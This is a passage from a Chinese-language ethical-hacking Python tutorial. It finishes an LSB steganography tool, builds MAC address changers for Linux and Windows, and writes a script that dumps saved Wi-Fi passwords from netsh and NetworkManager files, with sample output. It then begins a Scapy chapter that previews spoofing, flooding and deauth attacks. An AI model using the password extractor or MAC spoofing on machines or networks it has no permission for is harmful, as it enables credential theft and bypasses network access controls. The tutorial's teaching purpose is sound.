    parser.add_argument("-d", "--decode", help="Decode the following image")
    parser.add_argument("-b", "--n-bits", help="The number of least significant bits of the image to encode", type=int, default=2)
    args = parser.parse_args()
    if args.encode:
        # if the encode argument is specified
        if args.text:
            secret_data = args.text
        elif args.file:
            with open(args.file, "rb") as f:
                secret_data = f.read()
        input_image = args.encode
        # split the absolute path and the file
        path, file = os.path.split(input_image)
        # split the filename and the image extension
        filename, ext = file.split(".")
        output_image = os.path.join(path, f"{filename}_encoded.{ext}")
        # encode the data into the image
        encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
        # save the output image (encoded image)
        cv2.imwrite(output_image, encoded_image)
        print("[+] Saved encoded image.")
    if args.decode:
        input_image = args.decode
        if args.file:
            # decode the secret data from the image and write it to file
            decoded_data = decode(input_image, n_bits=args.n_bits, in_bytes=True)
            with open(args.file, "wb") as f:
                f.write(decoded_data)
            print(f"[+] File decoded, {args.file} is saved successfully.")
        else:
            # decode the secret data from the image and print it in the console
            decoded_data = decode(input_image, n_bits=args.n_bits)
            print("[+] Decoded data:", decoded_data)
```

这里我们添加了五个参数来传递：

- `-t`：如果我们想将文本编码到图像中，那么这是我们传递的参数。
- `-f`：如果我们想编码文件而不是文本，我们传递此参数以及文件路径。
- `-e`：我们想要隐藏数据的图像。
- `-d`：我们想要从中提取数据的图像。
- `-b`：要使用的最低有效位数。如果你有更大的数据，那么请确保增加此参数。我不建议高于 4，因为图像看起来会很糟糕，并且很明显图像出了问题。

## 运行代码

让我们运行我们的代码。现在我有这张图像（你可以在这里获取）：

![](img/image-5npks6oc.jpg)

让我们尝试将 `data.csv` 文件隐藏到其中：

```bash
$ python steganography.py -e image.PNG -f data.csv -b 1
```

我们使用 `-e` 参数传递图像，使用 `-f` 参数传递我们想要隐藏的文件。我还指定最低有效位数为一。不幸的是，看看输出：

```
[*] Maximum bytes to encode: 125028
[*] Data size: 370758
Traceback (most recent call last):
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography.py", line 135, in <module>
    encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography.py", line 27, in encode
    raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
ValueError: [!] Insufficient bytes (370758), need bigger image or less data.
```

这个错误是预期的，因为仅在每个像素值上使用一个位不足以隐藏整个 363KB 文件。因此，让我们增加位数（`-b` 参数）：

```bash
$ python steganography -e image.PNG -f data.csv -b 2
[*] Maximum bytes to encode: 250057
[*] Data size: 370758
Traceback (most recent call last):
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography.py", line 135, in <module>
    encoded_image = encode(image_name=input_image, secret_data=secret_data, n_bits=args.n_bits)
  File "E:\repos\pythoncode-tutorials\ethical-hacking\steganography\steganography.py", line 27, in encode
    raise ValueError(f"[!] Insufficient bytes ({len(secret_data)}), need bigger image or less data.")
ValueError: [!] Insufficient bytes (370758), need bigger image or less data.
```

两位仍然不够。最大可编码字节数为 250KB，我们需要大约 370KB。现在增加到 3：

```bash
$ python steganography.py -e image.PNG -f data.csv -b 3
[*] Maximum bytes to encode: 375086
[*] Data size: 370758
[*] Encoding data...
[+] Saved encoded image.
```

你现在会看到 `data.csv` 已成功编码到新的 `image_encoded.PNG` 中，并且它出现在当前目录中：

![](img/image-nonqio9l.png)

现在让我们从 `image_encoded.PNG` 中提取数据：

```bash
$ python steganography.py -d image_encoded.PNG -f data_decoded.csv -b 3
[+] Decoding...
[+] File decoded, data_decoded.csv is saved successfully.
```

太棒了！这次我将编码后的图像传递给 `-d` 参数。我还给了 `data_decoded.csv` 给 `-f` 作为要写入的结果文件名。让我们重新检查我们的目录：

![](img/image-a7pesanw.png)

如你所见，新文件出现与原始文件相同。请注意，你必须在编码和解码时设置相同的 `-b` 参数。

我强调你只在必要时（即当数据很大时）增加 `-b` 参数。我尝试将一个更大的文件（超过 700KB）隐藏到同一张图像中，允许的最低有效位是 6。以下是生成的编码图像的样子：

![](img/image-73u7lu2e.jpg)

所以图像显然有问题，因为像素值在 -64 和 +64 的范围内变化，所以这很多。

太棒了！你刚刚学习了如何在 Python 中自己实现隐写术！

你可能注意到，只有当最低有效位数（`-b` 参数）较低（例如一或二）时，生成的图像看起来与原始图像完全相同。因此，当有人看到图片时，他们将无法检测到其中是否有隐藏数据。

如果你想要隐藏的数据很大，那么请确保你拍摄高分辨率图像，而不是将 `-b` 参数增加到高于四的数字，因为这将非常明显地表明图片出了问题。

以下是一些你可以做的想法和挑战：

- 在将数据编码到图像中之前对其进行加密（这在隐写术中经常使用）。
- 尝试不同的图像和数据格式。
- 在视频而不是图像中编码大量数据（你可以使用 OpenCV 来完成此操作，因为视频只是照片序列）。

## 更改你的 MAC 地址

MAC 地址是分配给连接到网络的任何设备中每个网络接口的唯一标识符。更改此地址有许多好处，包括防止 MAC 地址阻止；如果你的 MAC 地址在接入点上被阻止，你只需更改它即可继续使用该网络。此外，如果你以某种方式获得了允许地址的列表，你可以将你的 MAC 更改为这些地址之一，你将能够连接到网络。

本节将教你如何在 Windows 和 Linux 环境中使用 Python 更改 MAC 地址。

我们不需要安装任何东西，因为我们将使用 Python 中的 `subprocess` 模块与 Linux 上的 `ifconfig` 命令和 Windows 上的 `getmac`、`reg` 和 `wmic` 命令进行交互。

### 在 Linux 上

打开一个新的 Python 文件并导入以下内容：

```python
import subprocess, string, random, re
```

我们可以选择随机化新的 MAC 地址或将其更改为指定的地址。因此，让我们创建一个函数来生成并返回一个 MAC 地址：

```python
def get_random_mac_address():
    """Generate and return a MAC address in the format of Linux"""
    # get the hexdigits uppercased
    uppercased_hexdigits = ''.join(set(string.hexdigits.upper()))
    # 2nd character must be 0, 2, 4, 6, 8, A, C, or E
    mac = ""
    for i in range(6):
        for j in range(2):
            if i == 0:
                mac += random.choice("02468ACE")
            else:
                mac += random.choice(uppercased_hexdigits)
        mac += ":"
    return mac.strip(":")
```

我们使用 `string` 模块获取 MAC 地址中使用的十六进制数字；我们删除小写字符并使用 `random` 模块从这些字符中采样。

接下来，让我们创建另一个函数，该函数使用 `ifconfig` 命令获取 Linux 机器的当前 MAC 地址：

```python
def get_current_mac_address(iface):
    # use the ifconfig command to get the interface details, including the MAC address
    output = subprocess.check_output(f"ifconfig {iface}", shell=True).decode()
    return re.search("ether (.+) ", output).group().split()[1].strip()
```

我们使用 `subprocess` 模块中的 `check_output()` 函数，该函数在默认 shell 上运行命令并返回命令输出。

MAC 地址位于“ether”一词之后；我们使用 `re.search()` 方法来获取它。

现在我们有了实用程序，让我们创建更改 MAC 地址的核心函数：

```python
def change_mac_address(iface, new_mac_address):
    # disable the network interface
    subprocess.check_output(f"ifconfig {iface} down", shell=True)
    # change the MAC
    subprocess.check_output(f"ifconfig {iface} hw ether {new_mac_address}", shell=True)
    # enable the network interface again
    subprocess.check_output(f"ifconfig {iface} up", shell=True)
```

`change_mac_address()` 函数非常简单地接受接口和新的 MAC 地址作为参数，禁用接口，更改 MAC 地址，然后再次启用它。

现在我们有了所有内容，让我们使用 `argparse` 模块来包装我们的脚本：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Python Mac Changer on Linux")
    parser.add_argument("interface", help="The network interface name on Linux")
    parser.add_argument("-r", "--random", action="store_true", help="Whether to generate a random MAC address")
    parser.add_argument("-m", "--mac", help="The new MAC you want to change to")
    args = parser.parse_args()
    iface = args.interface
    if args.random:
        # if random parameter is set, generate a random MAC
        new_mac_address = get_random_mac_address()
    elif args.mac:
        # if mac is set, use it instead
        new_mac_address = args.mac
    # get the current MAC address
    old_mac_address = get_current_mac_address(iface)
    print("[*] Old MAC address:", old_mac_address)
    # change the MAC address
    change_mac_address(iface, new_mac_address)
    # check if it's really changed
    new_mac_address = get_current_mac_address(iface)
    print("[+] New MAC address:", new_mac_address)
```

我们总共有三个参数要传递给此脚本：

- `interface`：你想要更改 MAC 地址的网络接口名称，你可以在 Linux 上使用 `ifconfig` 获取它。
- `-r`：我们是否生成随机 MAC 地址而不是指定的地址。
- `-m`：我们想要更改到的新 MAC 地址，不要与 `-r` 一起使用。

在主代码中，我们使用 `get_current_mac_address()` 函数获取旧 MAC，更改 MAC，然后再次运行 `get_current_mac_address()` 以检查它是否已更改。以下是运行：

```bash
$ python mac_address_changer_linux.py wlan0 -r
```

我的接口名称是 `wlan0`，我选择了 `-r` 来随机化 MAC 地址。以下是输出：

```
[*] Old MAC address: 84:76:04:07:40:59
[+] New MAC address: ee:52:93:6e:1c:f2
```

现在让我们更改为指定的 MAC 地址：

```bash
$ python mac_address_changer_linux.py wlan0 -m 00:FA:CE:DE:AD:00
[*] Old MAC address: ee:52:93:6e:1c:f2
[+] New MAC address: 00:fa:ce:de:ad:00
```

太好了！更改反映在机器和同一网络和路由器上的其他机器上。在下一小节中，我们为 Windows 机器上的 MAC 地址更改编写代码。

### 在 Windows 上

在 Windows 上，我们将使用三个主要命令，它们是：

- `getmac`：此命令返回网络接口列表及其 MAC 地址和传输名称；当接口未连接时，后者不显示。
- `reg`：这是用于与 Windows 注册表交互的命令。我们可以使用 `wmic` 来达到相同的目的。然而，我更喜欢直接使用 `reg`。
- `wmic`：我们将使用此命令来禁用和启用网络适配器，以反映 MAC 地址更改。

打开一个名为 `mac_address_changer_windows.py` 的新 Python 文件并添加以下内容：

```python
import subprocess, string, random
import regex as re

# the registry path of network interfaces
network_interface_reg_path = r"HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Class\{4d36e972-e325-11ce-bfc1-08002be10318}"
# the transport name regular expression, looks like {AF1B45DB-B5D4-46D0-B4EA-3E18FA49BF5F}
transport_name_regex = re.compile("{.+}")
# the MAC address regular expression
mac_address_regex = re.compile(r"([A-Z0-9]{2}[:-]){5}([A-Z0-9]{2})")
```

`network_interface_reg_path` 是注册表中网络接口详细信息所在的路径。我们使用 `transport_name_regex` 和 `mac_address_regex` 正则表达式分别从 `getmac` 命令中提取每个连接适配器的传输名称和 MAC 地址。

接下来，让我们创建两个简单的函数，一个用于生成随机 MAC 地址（像以前一样，但在 Windows 格式中），另一个用于在用户指定时清理 MAC 地址：

```python
def get_random_mac_address():
    """Generate and return a MAC address in the format of WINDOWS"""
    # get the hexdigits uppercased
    uppercased_hexdigits = ''.join(set(string.hexdigits.upper()))
    # 2nd character must be 2, 4, A, or E
    return random.choice(uppercased_hexdigits) + random.choice("24AE") + ''.join(random.sample(uppercased_hexdigits, k=10))

def clean_mac(mac):
    """Simple function to clean non hexadecimal characters from a MAC address
    mostly used to remove '-' and ':' from MAC address and also uppercase"""
    return ''.join(c for c in mac if c in string.hexdigits).upper()
```

出于某种原因，在 Windows 10 上，只有 2、4、A 和 E 字符可以作为 MAC 地址的第二个字符。我尝试了其他偶数字符，但没有成功。

以下是负责获取可用适配器 MAC 地址的函数：

```python
def get_connected_adapters_mac_address():
    # make a list to collect connected adapter's MAC addresses along with the transport name
    connected_adapters_mac = []
    # use the getmac command to extract
    for potential_mac in subprocess.check_output("getmac").decode().splitlines():
        # parse the MAC address from the line
        mac_address = mac_address_regex.search(potential_mac)
        # parse the transport name from the line
        transport_name = transport_name_regex.search(potential_mac)
        if mac_address and transport_name:
            # if a MAC and transport name are found, add them to our list
            connected_adapters_mac.append((mac_address.group(), transport_name.group()))
    return connected_adapters_mac
```

它使用 Windows 上的 `getmac` 命令，并返回 MAC 地址列表及其传输名称。

当上述函数返回多个适配器时，我们需要提示用户选择要更改 MAC 地址的适配器。以下函数执行此操作：

```python
def get_user_adapter_choice(connected_adapters_mac):
    # print the available adapters
    for i, option in enumerate(connected_adapters_mac):
        print(f"#{i}: {option[0]}, {option[1]}")
    if len(connected_adapters_mac) <= 1:
        # when there is only one adapter, choose it immediately
        return connected_adapters_mac[0]
    # prompt the user to choose a network adapter index
    try:
        choice = int(input("Please choose the interface you want to change the MAC address:"))
        # return the target chosen adapter's MAC and transport name that we'll use later to search for our adapter
        # using the reg QUERY command
        return connected_adapters_mac[choice]
    except:
        # if -for whatever reason- an error is raised, just quit the script
        print("Not a valid choice, quitting...")
        exit()
```

现在让我们创建一个函数来更改给定适配器传输名称的 MAC 地址，该名称是从 `getmac` 命令中提取的：

```python
def change_mac_address(adapter_transport_name, new_mac_address):
    # use reg QUERY command to get available adapters from the registry
    output = subprocess.check_output(f"reg QUERY " + network_interface_reg_path.replace("\\\\", "\\")).decode()
    for interface in re.findall(rf"{network_interface_reg_path}\\ \d+", output):
        # get the adapter index
        adapter_index = int(interface.split("\\")[-1])
        interface_content = subprocess.check_output(f"reg QUERY {interface.strip()}").decode()
        if adapter_transport_name in interface_content:
            # if the transport name of the adapter is found on the output of the reg QUERY command
            # then this is the adapter we're looking for
            # change the MAC address using reg ADD command
            changing_mac_output = subprocess.check_output(f"reg add {interface} /v NetworkAddress /d {new_mac_address} /f").decode()
            # print the command output
            print(changing_mac_output)
            # break out of the loop as we're done
            break
    # return the index of the changed adapter's MAC address
    return adapter_index
```

`change_mac_address()` 函数使用 Windows 上的 `reg QUERY` 命令来查询我们在脚本开头指定的 `network_interface_reg_path`，它将返回所有可用适配器的列表，我们通过其传输名称来区分目标适配器。

找到目标网络接口后，我们使用 `reg add` 命令在注册表中添加一个新的 `NetworkAddress` 条目，指定新的 MAC 地址。该函数还返回适配器索引，我们稍后在 `wmic` 命令中需要它。

当然，添加新的注册表条目后，MAC 地址更改不会立即反映。我们需要禁用适配器并再次启用它。以下函数执行此操作：

```python
def disable_adapter(adapter_index):
    # use wmic command to disable our adapter so the MAC address change is reflected
    disable_output = subprocess.check_output(f"wmic path win32_networkadapter where index={adapter_index} call disable").decode()
    return disable_output

def enable_adapter(adapter_index):
    # use wmic command to enable our adapter so the MAC address change is reflected
    enable_output = subprocess.check_output(f"wmic path win32_networkadapter where index={adapter_index} call enable").decode()
    return enable_output
```

适配器系统编号是 `wmic` 命令所需的，幸运的是，我们从之前的 `change_mac_address()` 函数中获取了它。

我们完成了！让我们制作主代码：

```python
if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Python Windows MAC changer")
    parser.add_argument("-r", "--random", action="store_true", help="Whether to generate a random MAC address")
    parser.add_argument("-m", "--mac", help="The new MAC you want to change to")
    args = parser.parse_args()
    if args.random:
        # if random parameter is set, generate a random MAC
        new_mac_address = get_random_mac_address()
    elif args.mac:
        # if mac is set, use it after cleaning
        new_mac_address = clean_mac(args.mac)
    connected_adapters_mac = get_connected_adapters_mac_address()
    old_mac_address, target_transport_name = get_user_adapter_choice(connected_adapters_mac)
    print("[*] Old MAC address:", old_mac_address)
    adapter_index = change_mac_address(target_transport_name, new_mac_address)
    print("[+] Changed to:", new_mac_address)
    disable_adapter(adapter_index)
    print("[+] Adapter is disabled")
    enable_adapter(adapter_index)
    print("[+] Adapter is enabled again")
```

由于网络接口选择是在运行脚本后提示的（当检测到两个或多个接口时），我们不必添加接口参数。

主代码很简单：

1. 我们使用 `get_connected_adapters_mac_address()` 获取所有连接的适配器。
2. 我们从用户那里获取输入，指示要定位哪个适配器。
3. 我们使用 `change_mac_address()` 为给定适配器的传输名称更改 MAC 地址。
4. 我们分别使用 `disable_adapter()` 和 `enable_adapter()` 禁用和启用适配器，以便反映 MAC 地址更改。

好了，我们完成了脚本。在你尝试之前，你必须确保以管理员身份运行它。我已将脚本命名为 `mac_address_changer_windows.py`：

```bash
$ python mac_address_changer_windows.py --help
usage: mac_address_changer_windows.py [-h] [-r] [-m MAC]

Python Windows MAC changer

optional arguments:
  -h, --help     show this help message and exit
  -r, --random    Whether to generate a random MAC address
  -m MAC, --mac MAC The new MAC you want to change to
```

让我们尝试随机 MAC：

```bash
$ python mac_address_changer_windows.py --random
#0: EE-9C-BC-AA-AA-AA, {0104C4B7-C06C-4062-AC09-9F9B977F2A55}
#1: 02-00-4C-4F-4F-50, {DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
Please choose the interface you want to change the MAC address:0
[*] Old MAC address: EE-9C-BC-AA-AA-AA
The operation completed successfully.
[+] Changed to: 5A8602E9CF3D
[+] Adapter is disabled
[+] Adapter is enabled again
```

我被提示选择适配器，我选择了第一个，MAC 地址更改为随机 MAC 地址。让我们用 `getmac` 命令确认：

```bash
$ getmac
Physical Address    Transport Name
=================== ==========================================================
5A-86-02-E9-CF-3D   \Device\Tcpip_{0104C4B7-C06C-4062-AC09-9F9B977F2A55}
02-00-4C-4F-4F-50   \Device\Tcpip_{DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
```

操作确实成功了！让我们尝试指定的 MAC：

```bash
$ python mac_address_changer_windows.py -m EE:DE:AD:BE:EF:EE
#0: 5A-86-02-E9-CF-3D, {0104C4B7-C06C-4062-AC09-9F9B977F2A55}
#1: 02-00-4C-4F-4F-50, {DD1B45DA-B5D4-46D0-B4EA-3E07FA35BF0F}
Please choose the interface you want to change the MAC address:0
[*] Old MAC address: 5A-86-02-E9-CF-3D
The operation completed successfully.
[+] Changed to: EEDEADBEEFEE
[+] Adapter is disabled
[+] Adapter is enabled again
```

太棒了！在本节中，你已经学习了如何在任何 Linux 或 Windows 机器上制作 MAC 地址更改器。

如果你的 Linux 机器上没有安装 `ifconfig` 命令，你必须通过 `apt install net-tools` 在 Debian/Ubuntu 上安装它，或者通过 `yum install net-tools` 在 Fedora/CentOS 上安装它。

## 提取保存的 Wi-Fi 密码

你可能已经知道，Wi-Fi 用于在不同位置连接到多个网络。你的机器肯定有一种方法可以将 Wi-Fi 密码存储在某个地方，这样下次连接时，你就不必重新输入它。本节将教你如何制作一个快速的 Python 脚本，以在 Windows 或基于 Unix 的机器上提取保存的 Wi-Fi 密码。

我们不需要安装任何第三方库，因为我们将使用 `subprocess` 与 Windows 上的 `netsh` 命令和基于 Unix 的系统（如 Linux）中的 `NetworkManager` 文件夹进行交互。

与更改 MAC 地址代码不同，我们将制作一个处理不同环境的不同代码的单个脚本，因此如果你在任一平台上，它将自动检测并相应地打印保存的密码。

我已将 Python 文件命名为 `extract_wifi_passwords.py`。导入库：

```python
import subprocess, os, re, configparser
from collections import namedtuple
```

### 在 Windows 上

在 Windows 上，要获取所有 Wi-Fi 名称（`ssids`），我们使用 `netsh wlan show profiles` 命令；以下函数使用 `subprocess` 模块调用该命令并将其解析为 Python：

```python
def get_windows_saved_ssids():
    """Returns a list of saved SSIDs in a Windows machine using netsh command"""
    # get all saved profiles in the PC
    output = subprocess.check_output("netsh wlan show profiles").decode()
    ssids = []
    profiles = re.findall(r"All User Profile\s(.*)", output)
    for profile in profiles:
        # for each SSID, remove spaces and colon
        ssid = profile.strip().strip(":").strip()
        # add to the list
        ssids.append(ssid)
    return ssids
```

我们使用正则表达式来查找网络配置文件。接下来，我们可以使用 `show profile [ssid] key=clear` 来获取该网络的密码：

```python
def get_windows_saved_wifi_passwords(verbose=1):
    """Extracts saved Wi-Fi passwords saved in a Windows machine, this function extracts data using netsh command in Windows
    Args:
        verbose (int, optional): whether to print saved profiles real-time. Defaults to 1.
    Returns:
        [list]: list of extracted profiles, a profile has the fields ["ssid", "ciphers", "key"]"""
    ssids = get_windows_saved_ssids()
    Profile = namedtuple("Profile", ["ssid", "ciphers", "key"])
    profiles = []
    for ssid in ssids:
        ssid_details = subprocess.check_output(f"""
            netsh wlan show profile "{ssid}" key=clear""").decode()
        # get the ciphers
        ciphers = re.findall(r"Cipher\s(.*)", ssid_details)
        # clear spaces and colon
        ciphers = "/".join([c.strip().strip(":").strip() for c in ciphers])
        # get the Wi-Fi password
        key = re.findall(r"Key Content\s(.*)", ssid_details)
        # clear spaces and colon
        try:
            key = key[0].strip().strip(":").strip()
        except IndexError:
            key = "None"
        profile = Profile(ssid=ssid, ciphers=ciphers, key=key)
        if verbose >= 1:
            print_windows_profile(profile)
        profiles.append(profile)
    return profiles
```

首先，我们调用 `get_windows_saved_ssids()` 来获取我们之前连接过的所有 SSID；然后我们初始化 `namedtuple` 以包含 `ssid`、`ciphers` 和 `key`。

我们为每个提取的 SSID 调用 `show profile [ssid] key=clear`，我们使用 `re.findall()` 解析密码和密钥（密码），然后使用简单的 `print_windows_profile()` 函数打印它：

```python
def print_windows_profile(profile):
    """Prints a single profile on Windows"""
    print(f"{profile.ssid:25}{profile.ciphers:15}{profile.key:50}")

def print_windows_profiles(verbose):
    """Prints all extracted SSIDs along with Key on Windows"""
    print("SSID           CIPHER(S)   KEY")
    get_windows_saved_wifi_passwords(verbose)
```

所以 `print_windows_profiles()` 打印所有 SSID 以及密码和密钥（密码）。

### 在基于 Unix 的系统上

这些系统是不同的；在 `/etc/NetworkManager/system-connections/` 目录中，所有以前连接的网络都位于此处，作为 INI 文件。我们只需读取这些文件并以可读格式打印它们：

```python
def get_linux_saved_wifi_passwords(verbose=1):
    """Extracts saved Wi-Fi passwords saved in a Linux machine, this function extracts data in the `/etc/NetworkManager/system-connections/` directory
    Args:
        verbose (int, optional): whether to print saved profiles real-time. Defaults to 1.
    Returns:
        [list]: list of extracted profiles, a profile has the fields ["ssid", "auth-alg", "key-mgmt", "psk"]"""
    network_connections_path = "/etc/NetworkManager/system-connections/"
    fields = ["ssid", "auth-alg", "key-mgmt", "psk"]
    Profile = namedtuple("Profile", [f.replace("-", "_") for f in fields])
    profiles = []
    for file in os.listdir(network_connections_path):
        data = {k.replace("-", "_"): None for k in fields}
        config = configparser.ConfigParser()
        config.read(os.path.join(network_connections_path, file))
        for _, section in config.items():
            for k, v in section.items():
                if k in fields:
                    data[k.replace("-", "_")] = v
        profile = Profile(**data)
        if verbose >= 1:
            print_linux_profile(profile)
        profiles.append(profile)
    return profiles
```

如前所述，我们使用 `os.listdir()` 函数列出该目录中的所有文件。然后我们使用 `configparser` 读取 INI 文件并遍历项目。如果我们找到感兴趣的字段，我们只需将它们包含在 `data` 中。

还有其他信息，但我们坚持使用 `ssid`、`auth-alg`、`key-mgmt` 和 `psk`（密码）。接下来，让我们现在调用函数：

```python
def print_linux_profile(profile):
    """Prints a single profile on Linux"""
    print(f"{str(profile.ssid):25}{str(profile.auth_alg):5}{str(profile.key_mgmt):10}{str(profile.psk):50}")

def print_linux_profiles(verbose):
    """Prints all extracted SSIDs along with Key (PSK) on Linux"""
    print("SSID           AUTH KEY-MGMT PSK")
    get_linux_saved_wifi_passwords(verbose)
```

### 包装代码并运行它

最后，让我们创建一个函数，根据我们的操作系统调用 `print_linux_profiles()` 或 `print_windows_profiles()`：

```python
def print_profiles(verbose=1):
    if os.name == "nt":
        print_windows_profiles(verbose)
    elif os.name == "posix":
        print_linux_profiles(verbose)
    else:
        raise NotImplemented("Code only works for either Linux or Windows")

if __name__ == "__main__":
    print_profiles()
```

运行脚本：

```bash
$ python get_wifi_passwords.py
```

以下是我的 Windows 机器上的输出：

```
SSID           CIPHER(S)    KEY
--------------------------------------------------
OPPO F9         CCMP/GCMP    0120123489
@Access Point       CCMP/GCMP    super123
HUAWEI P30        CCMP/GCMP    00055511
HOTEL VINCCI MARILLIA  CCMP      01012019
nadj           CCMP/GCMP    burger010
AndroidAP        CCMP/GCMP    185338019
mbsPoint          CCMP/GCMP    super123
```

以下是我的 Linux 机器上的输出：

```
SSID           AUTH KEY-MGMT  PSK
--------------------------------------------------
KNDOMA          open wpa-psk  5060012009690
TP-LINK_C4973F      None None    None
None           None None    None
Point          open wpa-psk  super123
```

好了，这就是本节的全部内容。我相信这对你来说是一段有用的代码，可以快速获取你的机器或你有权访问的任何机器上保存的 Wi-Fi 密码。

## 章节总结

在本章中，我们展示了如何使用 Python 进行数字取证调查。我们从 PDF 文档、视频、音频和图像中提取元数据。接下来，我们构建了 Python 脚本，从 Chrome 浏览器中提取密码和 cookie。之后，我们创建了一个 Python 程序，可以在两种环境（Windows 和基于 Unix 的系统）中更改你的 MAC 地址。最后，我们了解了如何使用 Python 提取保存的 Wi-Fi 密码。

# 第 5 章：使用 Scapy 进行数据包操作

### 简介

Scapy 是一个用于计算机网络的数据包操作工具；它是用 Python 编写的，可以使用简单的 API 在 Python 中伪造、解码、发送和捕获网络数据包。

它是一个强大的交互式数据包操作程序。它可以替代大多数经典的网络工具，例如 `hping`、`arpspoof`、`arping`，甚至 Nmap、`tcpdump` 和 `tshark` 的大部分部分。它还可以做这些工具无法做到的事情。

在本章中，我们将构建大量使用 Scapy 的有趣 Python 脚本：

- **DHCP 监听器**：我们构建一个 Python 脚本，该脚本查找 DNS 请求数据包并将其打印到控制台。由于大多数网络启用了 DHCP，你将能够捕获最近连接到你的网络的任何设备的重要信息。
- **网络扫描器**：一个简单的网络扫描器，使用 ARP 请求来发现同一网络中连接的设备。
- **Wi-Fi 扫描器**：我们将构建一个使用 Scapy 扫描附近 Wi-Fi 的扫描器。
- **SYN 洪泛**：最常见的拒绝服务攻击之一，我们将制作一个执行此操作的脚本。
- **创建虚假接入点**：我们将构建一个脚本，连续发送 802.11 信标帧以伪造附近的虚假接入点。
- **强制设备断开连接**：与信标帧类似，我们制作一个可以发送 802.11 去认证帧的 Python 代码。
- **ARP 欺骗**：你将学习如何伪造恶意 ARP 数据包并将其发送到网络中以进行中间人攻击。
- **检测 ARP 欺骗**：一个 Python 脚本，用于检测恶意 ARP 回复并在发生时警告用户。
- **DNS 欺骗**：在你使用 ARP 欺骗成为中间人之后，你可以实时修改受害者的数据包。在此脚本中，我们将针对 DNS 响应数据包并将响应域名更改为修改后的域名，以将目标用户转发到恶意网站。
- **嗅探 HTTP 数据包**：成为中间人的另一个用例是你可以嗅探许多包含有用信息的数据包，例如 HTTP 数据。
- **将代码注入 HTTP 响应**：与其只是查看数据包，为什么不修改它们并在用户访问的网站上包含恶意 Javascript、HTML 或 CSS 代码？
- **高级网络扫描器**：最后，我们构建了一个高级网络扫描器，它在大多数网络设置中都很稳健；我们捆绑了一堆扫描器，例如被动监控、ARP 扫描、UDP 扫描和 ICMP 扫描。我们甚至在其中包含了 DHCP 监听器。除此之外，你将能够编写超过 500 行的 Python 代码，并学习很多关于 Python 类、IP 地址、线程等知识。

本章的许多代码在 Windows 上将无法工作，特别是在需要监视模式的情况下。因此，我强烈建议你使用基于 Unix 的系统；Ubuntu 就可以。

然而，Kali Linux 是这里的最佳选择，因为我们需要的许多工具已经安装了。我也使用 Kali Linux 来运行脚本，因此你将获得与我类似的输出。

在我们开始之前，你必须安装 Scapy。如果你已经安装了它（你可以通过在 Python 中导入它来测试），那么请随意跳过下一节。

## 安装 Scapy

Scapy 在 Linux 和大多数 Unix 上原生运行，不需要 libpcap 库，但建议你安装它。值得注意的是，相同的代码库适用于两个 Python 版本（2 和 3），但你不应该使用 Python 2。

### 在 Windows 上

安装 Python 3 后，你需要安装 Npcap，这是 Nmap 项目的 Windows 网络数据包操作库。它基于已过时的 WinPcap 库，但在速度、可移植性、安全性和效率方面有许多重大改进。

要安装它，请转到此页面并选择 Npcap 安装程序，如下图所示：

![](img/image-46ilmc2v.png)

下载安装程序后，单击它，然后单击“我同意”，然后“安装”，就可以了。

现在我们已经安装了 Npcap，安装 Scapy 非常简单。你可以使用命令行中的以下命令执行此操作：

```bash
$ pip install scapy
```

之后，你应该已经在 Windows 机器上成功安装了 Scapy。

### 在 Linux 上

在 Linux 上，确保你的机器上安装了 `tcpdump`，Debian/Ubuntu：

```bash
$ apt update
$ apt install tcpdump
```

Fedora/CentOS：

```bash
$ yum install tcpdump
```

之后，你可以通过 pip 安装 Scapy：

```bash
$ pip install scapy
```

或使用 apt/yum：

```bash
$ apt install python-scapy
```

同样，如果你使用的是 Kali，你应该已经在 Python 3 上安装了 Scapy。

### 在 macOS 上

你需要安装 `libpcap`：

```bash
$ brew update
$ brew install libpcap
```

然后，通过 pip 安装 Scapy：

```bash
$ pip install scapy
```

## DHCP 监听器

### 简介

动态主机配置协议（DHCP）是一种网络协议，它为连接到网络的客户端提供从 DHCP 服务器获取 TCP/IP 配置信息（例如私有 IP 地址）的能力。

DHCP 服务器（接入点、路由器或在服务器中配置）动态地为连接到网络的每个设备分配 IP 地址和其他配置参数。

DHCP 协议使用用户数据报协议（UDP）在服务器和客户端之间进行通信。它通过两个端口号实现：服务器使用 UDP 端口 67，客户端使用 UDP 端口 68。

在本节中，我们将使用 Python 中的 Scapy 库制作一个简单的 DHCP 监听器。换句话说，我们将能够监听网络中的 DHCP 数据包，并在设备连接到我们所在的网络时提取有价值的信息。

要开始，当然，我们需要安装 Scapy：

```bash
$ pip install scapy
```

### 查找 DHCP 数据包

如果你熟悉 Scapy，你可能已经知道 Scapy 中的 `sniff()` 函数，该函数负责嗅探任何可以监控的数据包类型。幸运的是，为了移除我们不感兴趣的数据包，我们只需在 `sniff()` 函数中使用 `filter` 参数：

```python
from scapy.all import *
import time

def listen_dhcp():
    # Make sure it is DHCP with the filter options
    sniff(prn=print_packet, filter='udp and (port 67 or port 68)')
```

在 `listen_dhcp()` 函数中，我们调用 `sniff()` 函数并传递 `print_packet()` 函数，该函数将被定义为每当数据包被嗅探并匹配 `filter` 时执行的回调。

我们匹配属性中端口为 67 或 68 的 UDP 数据包以过滤 DHCP。

现在让我们定义 `print_packet()` 函数：

```python
def print_packet(packet):
    # initialize these variables to None at first
    target_mac, requested_ip, hostname, vendor_id = [None] * 4
    # get the MAC address of the requester
    if packet.haslayer(Ether):
        target_mac = packet.getlayer(Ether).src
    # get the DHCP options
    dhcp_options = packet[DHCP].options
    for item in dhcp_options:
        try:
            label, value = item
        except ValueError:
            continue
        if label == 'requested_addr':
            # get the requested IP
            requested_ip = value
        elif label == 'hostname':
            # get the hostname of the device
            hostname = value.decode()
        elif label == 'vendor_class_id':
            # get the vendor ID
            vendor_id = value.decode()
    if target_mac and vendor_id and hostname and requested_ip:
        # if all variables are not None, print the device details
